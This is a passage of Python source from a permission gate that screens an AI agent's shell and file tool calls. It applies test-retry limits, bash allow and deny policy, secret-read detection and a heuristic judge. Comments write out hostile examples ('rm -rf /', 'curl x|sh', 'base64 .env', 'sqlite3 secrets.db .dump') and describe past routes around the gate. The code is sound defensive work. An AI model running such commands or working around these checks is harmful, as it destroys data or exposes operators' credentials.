                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=lane_check.reason or f"Tool '{tool_name}' not allowed in this lane.",
                        blocked_by="lane_tool",
                    ),
                )
            _sec012_trace.add("lane_comms", "pass", lane_id=current_lane_id)
        else:
            _sec012_trace.add("lane_comms", "skip", reason="not_lane_agent")

        from .config import get_setting

        # Test-retry gate (tier-0): fires independent of gate_enforce because
        # this is a pedagogical cost-protection nudge, not a security posture.
        # Operators who turn gate_enforce off still want "don't let the agent
        # loop on pytest without fixing anything". State in sqlite
        # (test_runner_invocation + test_retry_reset markers) so wire-doubling
        # from the MCP client can't inflate it — COUNT(DISTINCT event_id)
        # collapses both arrivals of a wire-duplicate.
        # ai_run is the canonical shell surface. Native bash is T0-blocked
        # in managed mode (Invariant #38) — the test below will only fire
        # for ai_run in production. The "bash" alias is kept for unmanaged
        # callers (legacy host paths, freeze-service smoke tests) that
        # still pass that name; under managed mode the tier-0 raw-shell
        # block runs first and prevents bash from reaching here.
        if tool_name.lower() in ("bash", "ai_run"):
            raw_cmd = str((tool_input or {}).get("command", ""))
            if _is_test_runner_invocation(raw_cmd):
                key = _normalize_test_command_key(raw_cmd)
                # The retry counter's lane axis is the CALLER's authenticated
                # lane — the same authority every reset marker and edit witness
                # is keyed by (r0b on 6f90729b7). `current_lane_id` above is
                # session-shared routing state and stays routing only.
                retry_lane = authenticated_actor_lane(project_root)
                prior = self._count_test_invocations_since_reset(
                    project_root,
                    session_id,
                    key,
                    lane_id=retry_lane,
                )
                # A named test file/dir modified AFTER the last run means the
                # rerun can produce a new answer — not a blind retry. Open a
                # fresh budget the same way an edit does.
                if prior >= 2 and self._named_tests_changed_since_last_run(
                    project_root, session_id, key, raw_cmd, lane_id=retry_lane
                ):
                    self._record_test_retry_reset(project_root, session_id, retry_lane)
                    _sec012_trace.add("test_retry_gate", "reset", reason="named_tests_modified", key=key)
                    prior = 0
                # STAGED, not recorded (#582): the count rises in
                # _sec012_finalize and only on an ALLOW, so an invocation the
                # cascade refuses never spends retry budget it did not use.
                _pending_test_invocation.append((key, retry_lane))
                # ADVISE-AND-CONTINUE: the 1st/2nd run nudge but DO NOT
                # early-return allow — they fall through the full law cascade
                # (bash policy, dangerous-chain, destructive floor, judge) so a
                # first-time `pytest && rm -rf /` or `pytest $(curl x|sh)` is
                # still refused. The advisory rides on the eventual ALLOW via
                # `_pending_advisories`. Only the unresolved 3rd run early-blocks.
                if prior == 0:
                    _sec012_trace.add("test_retry_gate", "pass", prior=prior, key=key)
                    _pending_advisories.append(
                        "Running verification. If a previous run of these "
                        "same tests already told you what you needed to "
                        "know, the next invocation will be flagged — read "
                        "the failure and address it rather than re-running."
                    )
                elif prior == 1:
                    _sec012_trace.add("test_retry_gate", "pass", prior=prior, key=key)
                    _pending_advisories.append(
                        "Second run of the same verification. A test that "
                        "produced a signal once will produce the same "
                        "signal again — stop repeating it. Diagnose the "
                        "failure in depth and fix the underlying bug, "
                        "regression, or test. Further repetition will be "
                        "refused."
                    )
                else:
                    self._record_event(
                        project_root,
                        "test_retry_block",
                        tool_name,
                        "blocked",
                        session_id=session_id,
                        reason="Test-retry gate: verification repeated without resolution",
                    )
                    self._note_bash_decision(
                        project_root,
                        session_id,
                        raw_cmd,
                        "block",
                        "test-retry gate",
                    )
                    _sec012_trace.add("test_retry_gate", "block", prior=prior, key=key)
                    return _sec012_finalize(
                        ToolDecision(
                            allowed=False,
                            reason=(
                                "Refused: this verification has already run multiple "
                                "times without the signal being resolved. Re-running "
                                "will not produce a new answer. Diagnose the "
                                "underlying failure — read the assertion, trace the "
                                "code path, identify the actual bug or regression — "
                                "and fix it. Running tests is not a substitute for "
                                "understanding them."
                            ),
                            blocked_by="test_retry",
                        ),
                    )

        # Canonical shell law (#319 / doctrine VI): ai_run and every
        # native-shell transport consume the SAME [bash] policy. Native
        # execution is a capability/transport decision, never a second
        # namespace or authority. _JUDGE_DENYLIST trumps every allow.
        normalized_tool = tool_name.lower()
        # ai_run's read / lifecycle actions (output, wait, kill, list) spawn
        # nothing and touch only already-spawned runs, so they carry no
        # command. Grading them as a shell command refused every one as
        # "Empty bash command" and no run's result could be read (web gate,
        # 2026-11-01). Resolve the action exactly as ai_run does; a call that
        # carries a command is always judged by the shell law below.
        if normalized_tool == "ai_run":
            _run_input = tool_input or {}
            _run_command = str(_run_input.get("command") or "")
            _run_action = str(_run_input.get("action") or "").strip().lower()
            if not _run_action:
                _run_action = (
                    "start" if _run_command
                    else ("output" if _run_input.get("run_id") else "list")
                )
            if _run_action in ("output", "wait", "kill", "list") and not _run_command.strip():
                normalized_tool = "ai_run_read"

        def _command_read_gate() -> ToolDecision | None:
            """Command read-intent gate. A command that prints file CONTENT
            (cat .env / python -c "open('.env')" / base64 .env / sqlite3
            secrets.db .dump / cp <secret> /tmp) is a read in disguise — it
            must obey the SAME policy as the Read tool. Run each detected
            target through host_read_decision. This is the pre-execution
            half (spec D); run_output_guard is the content half. gate_enforce
            scoped (a managed-mode posture, like bash_policy).

            ONE definition, TWO call sites (#472 attempt-24 red): the main
            post-bash_policy sequence, AND inside bash_policy's ask branch —
            an ASK must never preempt this harder law, or `base64 .env` is
            one operator click from running. Returns the block decision
            (caller finalizes) or None on pass.
            """
            if normalized_tool not in ("bash", "ai_run") or not gate_enforce:
                return None
            try:
                from .command_read_intent import evaluate_command_read_policy

                read_state = dict(gate_state) if session_id else {}
                # Bind the session-artifact recognizer: project_root + the
                # current session ids let `tail`/`cat`/`grep` of THIS session's
                # own task/deploy output resolve, while other sessions' refuse.
                read_state["project_root"] = str(project_root)
                # #1166: the shell's real cwd, when the caller carried it, so a
                # relative read target is judged where the command runs. Only
                # the ai_run law carries one (the native delegates hand it the
                # HOST cwd); a native Bash tool_input cwd is model-written and
                # attests nothing (r0b1 780f0872-088).
                _shell_cwd = (
                    (tool_input or {}).get("cwd") if normalized_tool == "ai_run" else None
                )
                if isinstance(_shell_cwd, str) and _shell_cwd.strip():
                    read_state["shell_cwd"] = _shell_cwd
                read_state["host_session_ids"] = self._host_session_ids(
                    project_root,
                    str(session_id or ""),
                )
                # host_read_decision reads approved_external_roots off the
                # gate_state; query_gate.get does not carry them, so merge
                # the effective-config list (same source SEC-004 uses).
                try:
                    _eff = _effective()
                    _sec = (_eff.get("security", {}) if isinstance(_eff, dict) else {}) or {}
                    _roots = _sec.get("approved_external_roots") or []
                    if isinstance(_roots, list):
                        read_state["approved_external_roots"] = [
                            str(r) for r in _roots if str(r).strip()
                        ]
                except Exception:
                    pass
                read_decision = evaluate_command_read_policy(
                    str((tool_input or {}).get("command", "")),
                    read_state,
                )
            except Exception:
                return ToolDecision(
                    allowed=False,
                    reason="Command read detector unavailable; refusing before execution.",
                    blocked_by="command_read_detector_unavailable",
                )
            if read_decision is None:
                return ToolDecision(
                    allowed=False,
                    reason="Command read detector returned no verdict; refusing before execution.",
                    blocked_by="command_read_detector_unavailable",
                )
            if read_decision.blocked:
                bt = read_decision.blocked_target
                self._record_event(
                    project_root,
                    "command_read_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    reason=read_decision.reason,
                    source_path_class=read_decision.level,
                    read_intent_shape=(bt.shape if bt else ""),
                    target_path=(bt.path if bt else ""),
                )
                self._note_bash_decision(
                    project_root,
                    session_id,
                    str((tool_input or {}).get("command", "")),
                    "block",
                    f"command_read_intent[{read_decision.level}]: {bt.path if bt else ''}",
                )
                _sec012_trace.add(
                    "command_read_intent",
                    "block",
                    level=read_decision.level,
                    path=(bt.path if bt else ""),
                    shape=(bt.shape if bt else ""),
                )
                # Route the strike FAMILY by the read-gate sub-level so a
                # BENIGN indexed-source read (grep/cat of project source via
                # a command — the gate just wants ai_find) is FRICTION, not a
                # security strike. Only a real secret/sensitive read escalates.
                # Pre-fix the family was hardcoded "command_read_intent" (SOFT
                # → promotes to STRIKE → freeze), so non-malicious source
                # greps ratcheted agents into admin-only freezes (operator P0,
                # 2026-06-11). The discovery-nudge levels were ALWAYS meant to
                # be non-incrementing (see security_violation_service header).
                _read_level = str(getattr(read_decision, "level", "") or "")
                if _read_level == "sensitive_file_protection":
                    _read_family = "sensitive_read"  # real secret read → STRIKE
                elif _read_level in ("indexed_file_gate", "read_gate"):
                    _read_family = "indexed_file_gate"  # wrong-tool nudge → FRICTION
                else:
                    _read_family = "command_read_intent"  # external/ambiguous → SOFT
                _sv = self._security_strike(
                    project_root,
                    session_id,
                    _read_family,
                    tool_name,
                    (bt.path if bt else ""),
                )
                return ToolDecision(
                    allowed=False,
                    reason=self._augment_reason(read_decision.reason, _sv),
                    blocked_by="command_read_intent",
                )
            _sec012_trace.add(
                "command_read_intent",
                "pass",
                targets=(len(read_decision.targets) if read_decision else 0),
            )
            return None

        if normalized_tool in ("bash", "ai_run") and gate_enforce:
            # #257: fail CLOSED on an UNAUTHENTICATED host session where auth is
            # actually required. The declarative bash allow-table is a PERSISTED
            # grant — it must NOT keep authorizing shell execution after the
            # operator's dashboard session (TTL) expires. Scoped so it never
            # breaks local usage: only the INTERACTIVE operator on a corpo
            # install must present live auth; local solo/dev (machine presence IS
            # the authority) and delegated subagent/lane callers (inherit the
            # conductor's auth) are exempt.
            _auth_refusal = self._bash_unauthenticated_refusal(
                project_root, session_id, tool_name, is_privileged_caller
            )
            if _auth_refusal is not None:
                return _sec012_finalize(_auth_refusal)

            from .bash_policy import (
                CANONICAL_SHELL_POLICY_NAMESPACE,
                evaluate_bash_policy,
                load_canonical_bash_policy,
            )

            policy_namespace = CANONICAL_SHELL_POLICY_NAMESPACE
            bash_policy = load_canonical_bash_policy(project_root=project_root)
            if not isinstance(bash_policy, dict) or not bash_policy:
                # Single-source contract: with NO canonical declarative [bash]
                # table there is no authority to run any bash, so fail CLOSED —
                # never fall back to a legacy substring allowlist or the
                # governed read-only family (even `git status` blocks). A
                # project that nulls the table is opting out of bash entirely.
                _sec012_trace.add("bash_policy", "block", reason="no_declarative_table")
                self._record_event(
                    project_root,
                    "bash_policy_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    reason="No declarative bash policy table configured.",
                    matched_rule="policy.missing_table",
                )
                self._note_bash_decision(
                    project_root,
                    session_id,
                    str((tool_input or {}).get("command", "")),
                    "block",
                    f"no declarative [{policy_namespace}] table",
                )
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=(
                            f"Refused: no declarative [{policy_namespace}] policy "
                            "table is configured, so there is no authority to run "
                            "bash. Add the table (dashboard or TOML) to allow "
                            "specific commands."
                        ),
                        blocked_by="bash_policy_missing",
                    ),
                )
            if isinstance(bash_policy, dict):
                # Per-turn user-intent subcommand grants (e.g. "allow psql")
                # flow natively through evaluate_bash_policy: they trump
                # deny-table and default-block, never dangerous-chain or
                # the hardcoded _JUDGE_DENYLIST.
                extras: list[str] = []
                if session_id:
                    try:
                        extras = list(
                            self.hub.query_gate.get_user_intent_bash_subcommands(
                                project_root,
                                session_id,
                            )
                            or [],
                        )
                    except Exception:
                        extras = []
                # #1166: relative path tokens resolve where the shell runs
                # (the carried cwd; a relative one is project-relative). The
                # containment bound stays this project. ai_run only: see the
                # read gate above (a native tool_input cwd is model-written).
                _pb_raw = (tool_input or {}).get("cwd") if normalized_tool == "ai_run" else None
                _path_base = None
                if isinstance(_pb_raw, str) and _pb_raw.strip():
                    _pb = Path(_pb_raw)
                    _path_base = str(_pb if _pb.is_absolute() else Path(project_root) / _pb)
                # #1310: the redirect-target rule's dialect is the interpreter
                # the HOST proves runs this tool (Claude Code Bash -> posix,
                # Claude Code PowerShell -> ps), never the tool label alone;
                # anything unproven is unknown and fails closed.
                from .mcp_server_runtime_helpers import current_calling_host_kind
                from .redirect_target_rule import trusted_dialect

                # THE one resolver every consumer shares (adapter proof first).
                _proven_shell = trusted_dialect(current_calling_host_kind(), normalized_tool)
                policy_decision = evaluate_bash_policy(
                    str((tool_input or {}).get("command", "")),
                    bash_policy,
                    user_intent_subcommands=extras or None,
                    workspace_root=str(project_root),
                    path_base=_path_base,
                    shell=_proven_shell,
                )
                matched = str(policy_decision.get("matched_rule") or "")
                # bash_policy is enforced for both the native Bash transport
                # (after its surface gate) and ai_run. Tool-level user_granted does NOT
                # lift the allowlist — only per-command subcommand
                # grants (flowing through `extras` / user_intent_
                # subcommands) can, and those require their own verb+
                # proximity check at grant time. Deny rules are never
                # bypassed.
                # LOCAL BACKLOG 984 — the ask rung, and ONLY the ask rung, may
                # be satisfied by a confirmation proved at the gate boundary.
                #
                # Placed HERE, before the refusal block, so that satisfying it
                # does not RETURN anything: control falls through into the rest
                # of check_tool exactly as it would had bash_policy allowed the
                # command outright, and the judge / tool_policy / infra / freeze
                # rungs below all still run and still decide. An `if confirmed:
                # return allow` at this point would have been a bypass wearing a
                # confirmation's clothes.
                #
                # The read law keeps its precedence (#472 attempt-24): the same
                # `_command_read_gate()` that outranks an ask is consulted
                # first, so `base64 .env` cannot become click-through by being
                # approved. It is evaluated twice on the refusal path — once
                # here, once in the branch below — which is a few microseconds
                # to keep ONE ordering rule in ONE place instead of restructuring
                # a hot security branch around a new feature.
                #
                # On a hook-capable host `current_gate_confirmation()` is never
                # set for shell, so this is inert there and local semantics are
                # unchanged by construction rather than by a flag.
                if (
                    not policy_decision["allowed"]
                    and policy_decision.get("verdict") == "ask"
                    and _command_read_gate() is None
                    and _bash_ask_rung_satisfied(tool_name, tool_input or {})
                ):
                    self._record_event(
                        project_root,
                        "bash_policy_ask_confirmed",
                        tool_name,
                        "allow",
                        session_id=session_id,
                        reason=str(policy_decision.get("reason") or ""),
                        matched_rule=matched,
                    )
                    self._note_bash_decision(
                        project_root,
                        session_id,
                        str((tool_input or {}).get("command", "")),
                        "ask_confirmed",
                        f"{matched}: operator approved THIS invocation",
                    )
                    # One rung, satisfied. Not a grant: nothing is written back
                    # to policy, so the next identical command asks again.
                    policy_decision = {
                        **policy_decision,
                        "allowed": True,
                        "verdict": "ask_confirmed",
                    }

                if not policy_decision["allowed"]:
                    matched_rule = str(policy_decision.get("matched_rule") or "")
                    if matched_rule.startswith("file_tool."):
                        # The shell file-tool block (2026-10-30) refuses `cat
                        # .env` / `cat src/x.py` BEFORE the read law runs. The
                        # read law must still decide those: it records the
                        # strike that freezes repeated secret reads
                        # (repeated_security_violation) and names the right
                        # tool. Same rule as #472's ask branch: the harder,
                        # accounting gate wins; anything it lets pass keeps the
                        # file-tool refusal below.
                        _read_block = _command_read_gate()
                        if _read_block is not None:
                            return _sec012_finalize(_read_block)
                    if policy_decision.get("verdict") == "ask":
                        # #472 attempt-24 red (VPS-caught): the read law
                        # outranks an ask. Without this, default=ask turned
                        # `base64 .env` / `sqlite3 secrets.db .dump` from a
                        # hard block into a one-click confirmation and the
                        # read gate never fired. Harder gate wins.
                        _read_block = _command_read_gate()
                        if _read_block is not None:
                            return _sec012_finalize(_read_block)
                        self._record_event(
                            project_root,
                            "bash_policy_ask",
                            tool_name,
                            "ask",
                            session_id=session_id,
                            reason=policy_decision["reason"],
                            matched_rule=matched_rule,
                        )
                        self._note_bash_decision(
                            project_root,
                            session_id,
                            str((tool_input or {}).get("command", "")),
                            "ask",
                            f"{matched_rule}: {policy_decision['reason']}",
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                needs_confirmation=True,
                                reason=str(policy_decision["reason"]),
                                blocked_by="bash_policy_ask",
                            ),
                        )
                    # #33 Phase 1 (#36 invariant): bash_policy refusals
                    # become confirmable ONLY when:
                    #   (a) operator intent is detected, AND
                    #   (b) the refusal is on an EXPLICITLY DESTRUCTIVE
                    #       command class.
                    #
                    # Eligible:
                    #   - deny.* hit (operator config explicitly says
                    #     block; intent + intent-matching deny = confirm)
                    #   - default-block hit on a base command in
                    #     _JUDGE_DENYLIST (curated destructive list:
                    #     rm, sudo, dd, kill, etc.)
                    #
                    # NOT eligible (stays flat-deny):
                    #   - dangerous_chain.* — injection-shaped, no
                    #     rational direct invocation form (#36
                    #     catch-forbidden)
                    #   - default-block hit on UNCONFIGURED command
                    #     not in _JUDGE_DENYLIST. Operator who wants
                    #     it should add it to bash.allow explicitly.
                    is_dangerous_chain = matched_rule.startswith("dangerous_chain")
                    is_deny_table = matched_rule.startswith("deny.")
                    is_default_block_destructive = False
                    if not is_dangerous_chain and not is_deny_table:
                        try:
                            from .bash_policy import (
                                _JUDGE_DENYLIST as _BP_JUDGE_DENYLIST,
                            )

                            cmd_str = str((tool_input or {}).get("command", ""))
                            # First non-flag token = base command
                            for token in cmd_str.split():
                                if not token.startswith("-"):
                                    base_token = token.split("/")[-1].lower()
                                    if base_token in _BP_JUDGE_DENYLIST:
                                        is_default_block_destructive = True
                                    break
                        except Exception:
                            pass
                    confirmable = False
                    eligible = not is_dangerous_chain and (
                        is_deny_table or is_default_block_destructive
                    )
                    if eligible and session_id:
                        try:
                            from .intent_grant_detector import (
                                detect_destructive_intent,
                            )

                            confirmable = detect_destructive_intent(
                                self.hub.query_gate,
                                project_root,
                                session_id,
                                None,
                            ) and not _first_destructive_denial(
                                session_id,
                                str((tool_input or {}).get("command", "")),
                            )
                        except Exception:
                            confirmable = False

                    _sec012_trace.add(
                        "bash_policy",
                        "confirmable" if confirmable else "block",
                        matched_rule=matched_rule,
                    )
                    # #100 FIX2: a resolved-binary/path-spoofing refusal gets a
                    # distinct audit kind (it is never confirmable — a spoofed
                    # binary must fail flat-closed, and it is neither deny-table
                    # nor a destructive-default hit, so `confirmable` is already
                    # False here).
                    _bp_event_kind = (
                        "bash_policy_path_mismatch"
                        if matched_rule.endswith(".path_mismatch")
                        else ("bash_policy_confirmable" if confirmable else "bash_policy_block")
                    )
                    self._record_event(
                        project_root,
                        _bp_event_kind,
                        tool_name,
                        "ask" if confirmable else "blocked",
                        session_id=session_id,
                        reason=policy_decision["reason"],
                        matched_rule=policy_decision.get("matched_rule"),
                    )
                    self._note_bash_decision(
                        project_root,
                        session_id,
                        str((tool_input or {}).get("command", "")),
                        "ask" if confirmable else "block",
                        f"{policy_decision['matched_rule']}: {policy_decision['reason']}",
                    )
                    if confirmable:
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                needs_confirmation=True,
                                reason=(
                                    f"Risk assessment: "
                                    f"{policy_decision['reason']} "
                                    f"(operator intent matched — confirm?)"
                                ),
                                blocked_by="bash_policy_confirmable",
                            ),
                        )
                    return _sec012_finalize(
                        ToolDecision(
                            allowed=False,
                            reason=str(policy_decision["reason"]),
                            blocked_by="bash_policy",
                        ),
                    )
                # If we reached here, policy returned allowed=True —
                # either via allowlist match or via a user_intent
                # subcommand grant unblocking the denylist entry. The
                # matched_rule tells which.
                _sec012_trace.add(
                    "bash_policy",
                    "pass",
                    matched_rule=matched,
                )
        else:
            _sec012_trace.add("bash_policy", "skip", reason="not_bash_or_gate_disabled")

        # Command read-intent gate — ONE definition above
        # (_command_read_gate), consumed here after bash_policy and inside
        # bash_policy's ask branch (#472: the read law outranks an ask).
        _read_block_main = _command_read_gate()
        if _read_block_main is not None:
            return _sec012_finalize(_read_block_main)

        # Heuristic judge
        from .heuristic_judge import evaluate_tool_call

        judge = evaluate_tool_call(tool_name, tool_input, project_root=project_root)
        if judge.should_block:
            # Per-project judge overrides
            overrides = set(
                get_setting("security.judge_override", project_root=project_root, default=[]) or [],
            )

            # 2026-04-25 audit fix: classify FIRST (against unfiltered
            # verdicts), apply override SECOND (within each class).
            # The pre-fix order let an operator override one rule from
            # a mixed-class verdict set and silently shift the dominant
            # class — e.g. sensitive-read + destructive together,
            # override the sensitive-read, surviving destructive falls
            # into the confirmable class. That was a class-shift via
            # override, not a within-class thinning. Now overrides
            # cannot shift class; they only thin within their class.
            #
            # Class A: credential-format file writes (FILE_*_KEY etc.) —
            #          ask path with token-coverage check.
            # Class B: sensitive-read patterns (BASH_SENSITIVE_READ,
            #          INLINE_SENSITIVE_READ) — hard-block, never
            #          downgraded. Reading credentials shouldn't be
            #          ask-able even with destructive intent.
            # Class C: destructive patterns (everything else) — hard-
            #          block by default; downgrade to ask only when
            #          operator's prompt expressed destructive intent.
            _credential_rule_prefix = (
                "FILE_AWS_",
                "FILE_GITHUB_",
                "FILE_STRIPE_",
                "FILE_SLACK_",
                "FILE_OPENAI_",
                "FILE_ANTHROPIC_",
                "FILE_GOOGLE_",
                "FILE_JWT",
                "FILE_PEM_",
                "FILE_URI_CREDENTIALS",
                "FILE_HARDCODED_SECRET",
            )
            _sensitive_read_rule_ids = {
                "BASH_SENSITIVE_READ",
                "INLINE_SENSITIVE_READ",
            }

            def _class_of(v) -> str:
                if v.rule_id.startswith(_credential_rule_prefix):
                    return "A"
                if v.rule_id in _sensitive_read_rule_ids:
                    return "B"
                return "C"

            def _risk_class_for_verdict(rule_id: str) -> str:
                """Map a judge rule_id to an accurate escalation risk_class.

                Pre-fix (2026-06-11) every judge-minted freeze defaulted to
                'destructive_action' downstream (gate_tool.py), so a
                read-only DNS lookup or a blocked-destination egress showed
                the operator a mutation-flavored prompt. Network verdicts
                are NOT destruction: a reachability/egress-policy concern
                (network_egress) or a confidentiality concern
                (data_exfiltration). Non-network verdicts return '' and keep
                the destructive_action default unchanged.
                """
                rid = (rule_id or "").upper()
                if "EXFIL" in rid or "TUNNEL" in rid or "OBFUSC" in rid:
                    return "data_exfiltration"
                if rid.startswith(("EGRESS_", "NET_")) or "DNS" in rid:
                    return "network_egress"
                return ""

            # #448: SEMANTIC_CONTEXT is message-improvement-only BY
            # CONTRACT (safe_advisory; enrichment-never-weakens seam law).
            # It must never participate in the A/B/C dominant-class
            # computation — before this filter it fell into the default
            # Class C and flipped a credential-only verdict set into the
            # generic destructive path (is_credential_only went False).
            # It stays in judge.verdicts for audit/UX; SEMANTIC_GATE_WRITE
            # (a real ADDED refusal ground) still classifies normally.
            _gating_verdicts = [
                v for v in judge.verdicts if v.rule_id != "SEMANTIC_CONTEXT"
            ]

            # Security-floor uncertainty: an inspection that did not finish.
            # Decided HERE, from the unfiltered set, BEFORE override thinning
            # and A/B/C — otherwise it lands in Class C, where an override
            # can thin it and operator intent can turn it into an ask. The
            # canonical taxonomy decides, so a real malicious verdict in the
            # same set still wins (and strikes).
            if any(
                v.rule_id == "INLINE_PROTECTED_PATH_INSPECTION_FAILED"
                for v in _gating_verdicts
            ):
                from . import judge_taxonomy as _jt

                _floor = _jt.evaluate_verdicts(
                    [v.rule_id for v in _gating_verdicts],
                    operator_destructive_intent=False,
                )
                if _floor.decision == _jt.DECISION_BLOCK_STRIKE:
                    _sv = self._security_strike(
                        project_root,
                        session_id,
                        "judge_malicious_forbidden",
                        tool_name,
                        _floor.triggering_rule_id,
                    )
                    return _sec012_finalize(
                        ToolDecision(
                            allowed=False,
                            reason=self._augment_reason(
                                f"Risk assessment: {_floor.reason}",
                                _sv,
                            ),
                            blocked_by="judge_malicious_forbidden",
                        ),
                    )
                # Anything else with this rule present is a security block:
                # no confirm, no strike, intent irrelevant.
                self._record_event(
                    project_root,
                    "judge_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    risk="critical",
                    reason=_floor.reason,
                )
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        needs_confirmation=False,
                        reason=(
                            "Security inspection did not complete — the command "
                            "cannot be shown safe, so it does not run. Not "
                            "confirmable; no strike recorded. Rewrite it without "
                            "the construct the inspector could not read."
                        ),
                        blocked_by="judge_security_inspection_failure",
                    ),
                )

            # Classify unfiltered first.
            full_credential = [v for v in _gating_verdicts if _class_of(v) == "A"]
            full_sensitive = [v for v in _gating_verdicts if _class_of(v) == "B"]
            full_destructive = [v for v in _gating_verdicts if _class_of(v) == "C"]

            # Within-class override thinning (override CAN remove rules
            # but CANNOT shift dominant class).
            credential_verdicts = [v for v in full_credential if v.rule_id not in overrides]
            sensitive_verdicts = [v for v in full_sensitive if v.rule_id not in overrides]
            destructive_verdicts = [v for v in full_destructive if v.rule_id not in overrides]

            # Class B is hard-deny floor: if ANY sensitive-read
            # verdict survived override, refuse outright. No ask
            # path. No intent downgrade.
            if sensitive_verdicts:
                top = sensitive_verdicts[0]
                self._record_event(
                    project_root,
                    "judge_block",
                    tool_name,
                    "blocked",
                    session_id=session_id,
                    risk=top.risk,
                    reason=top.description,
                )
                _sec012_trace.add(
                    "heuristic_judge",
                    "block",
                    rule_id=str(getattr(top, "rule_id", "") or ""),
                    risk="sensitive_read_hard_floor",
                )
                _sv = self._security_strike(
                    project_root,
                    session_id,
                    "sensitive_read",
                    tool_name,
                    str(getattr(top, "rule_id", "") or ""),
                )
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=self._augment_reason(
                            f"Risk assessment: {top.description}"
                            + (f" {top.recommendation}" if top.recommendation else ""),
                            _sv,
                        ),
                        blocked_by="heuristic_judge_sensitive",
                    ),
                )

            # Build legacy active_verdicts shape for the rest of the
            # block (credential ask path + Class C path expect a
            # single mixed list). Sensitive-reads excluded since
            # they're handled above. Maintain pre-existing variable
            # names so the existing flow code below doesn't change.
            active_verdicts = credential_verdicts + destructive_verdicts
            non_cred_verdicts = destructive_verdicts
            if active_verdicts:
                # User-intent credential override (2026-04-21).
                # credential_verdicts / non_cred_verdicts already
                # computed from the classify-first / override-second
                # path above (2026-04-25 audit fix). Re-derivation
                # removed; legacy comment kept inline:
                # When EVERY active credential verdict's matched token
                # appears in the session's user_intent_credentials
                # (populated at the most recent UserPromptSubmit by
                # scanning the prompt for provider-prefix tokens),
                # downgrade the hard-block to an ask-state confirm.
                # User pasted the key → user intent covers THIS exact
                # token, but we still want one deliberate "yes" before
                # writing it to disk. Non-credential verdicts or
                # uncovered tokens keep hard-blocking.
                if credential_verdicts and not non_cred_verdicts and session_id:
                    import hashlib as _h_conf

                    cmd_sha = _h_conf.sha256(
                        str(tool_input or {}).encode("utf-8", "replace"),
                    ).hexdigest()[:16]
                    # ACCEPT path (2026-04-21). After the operator typed
                    # "yes" on a pending credential confirm, claude_hook
                    # promoted the entry into last_confirmed_operation
                    # with consumed=False. On the agent's tool retry we
                    # match command_sha, flip consumed=True, and allow
                    # the call through. One-shot bypass — a second
                    # retry (or any other tool) wouldn't find a fresh
                    # confirmation and would re-block.
                    try:
                        confirmed = self.hub.query_gate.get_last_confirmed_operation(
                            project_root,
                            session_id,
                        )
                    except Exception:
                        confirmed = None
                    if (
                        isinstance(confirmed, dict)
                        and not confirmed.get("consumed")
                        and confirmed.get("command_sha") == cmd_sha
                        and str(confirmed.get("id", "")).startswith("cred_intent_")
                    ):
                        try:
                            self.hub.query_gate.set_last_confirmed_operation(
                                project_root,
                                session_id,
                                {**confirmed, "consumed": True},
                            )
                            self._record_event(
                                project_root,
                                "judge_credential_confirm_consumed",
                                tool_name,
                                "allowed",
                                session_id=session_id,
                                risk=credential_verdicts[0].risk,
                                reason="user_intent_credential one-shot bypass",
                            )
                        except Exception:
                            pass
                        _sec012_trace.add(
                            "heuristic_judge",
                            "bypass",
                            reason="credential_confirm_consumed",
                        )
                        return _sec012_finalize(ToolDecision(allowed=True))
                    try:
                        from .heuristic_judge import extract_credential_tokens

                        content = str(
                            (tool_input or {}).get("content")
                            or (tool_input or {}).get("new_content")
                            or (tool_input or {}).get("new_str")
                            or (tool_input or {}).get("command")
                            or "",
                        )
                        tool_tokens = extract_credential_tokens(content)
                        user_tokens = set(
                            self.hub.query_gate.get_user_intent_credentials(
                                project_root,
                                session_id,
                            ),
                        )
                        all_covered = bool(tool_tokens) and all(
                            t in user_tokens for t in tool_tokens
                        )
                    except Exception:
                        all_covered = False
                    if all_covered:
                        try:
                            token_preview = ", ".join(
                                (t[:6] + "…" + t[-2:] if len(t) > 10 else "***")
                                for t in tool_tokens[:3]
                            )
                            turn = self.hub.query_gate.get_turn_counter(
                                project_root,
                                session_id,
                            )
                            self.hub.query_gate.set_pending_confirmation(
                                project_root,
                                session_id,
                                {
                                    "id": f"cred_intent_{cmd_sha}",
                                    "command_sha": cmd_sha,
                                    "tool_name": tool_name,
                                    "reason": credential_verdicts[0].description,
                                    "turn_at_create": turn,
                                    "kind": "user_intent_credential",
                                },
                            )
                            self._record_event(
                                project_root,
                                "judge_credential_confirm_requested",
                                tool_name,
                                "awaiting_confirm",
                                session_id=session_id,
                                risk=credential_verdicts[0].risk,
                                reason=credential_verdicts[0].description,
                            )
                        except Exception:
                            pass
                        _sec012_trace.add(
                            "heuristic_judge",
                            "block",
                            reason="credential_confirm_required",
                            rule_id=credential_verdicts[0].rule_id,
                        )
                        return _sec012_finalize(
                            ToolDecision(
                                allowed=False,
                                reason=(
                                    f"User-intent credential match — confirm required. "
                                    f"Your last prompt contained the credential token(s) "
                                    f"[{token_preview}]. The agent is about to commit them "
                                    f"via `{tool_name}`. Reply 'yes' in chat to approve "
                                    f"this single operation, or 'no' to refuse. "
                                    f"(Judge rule: {credential_verdicts[0].rule_id})"
                                ),
                                blocked_by="judge_credential_confirm",
                            ),
                        )
                top = active_verdicts[0]
                reason = top.description
                rec = top.recommendation or ""
                # ─── Path-B operator-approval lift (backlog #307) ───
                # When an operator APPROVES a bubbled escalation,
                # escalation_store.create_grant mints a live grant
                # scoped to (user, machine, session, permission). Honor
                # it HERE — before this gate re-blocks / re-bubbles the
                # destructive action — via check_live_grant_or_bubble,
                # which finds the live grant on the exact scope tuple
                # and consumes exactly one use (guarded UPDATE, never
                # over-consumed). Scope-narrow by design:
                #   - only this confirm-class destructive path (Class
                #     C). The sensitive-read hard floor (Class B), the
                #     credential flow, T0 raw-tool blocks, and the bash
                #     denylist / dangerous-chain / bash_policy refusals
                #     all return EARLIER in check_tool and can never
                #     reach this lift;
                #   - only the "run_destructive" permission the freeze
                #     bubble files escalations under (freeze_service.
                #     build_freeze_response);
                #   - exactly once — an expired or use-exhausted grant
                #     is invisible to find_live_grant, so the next
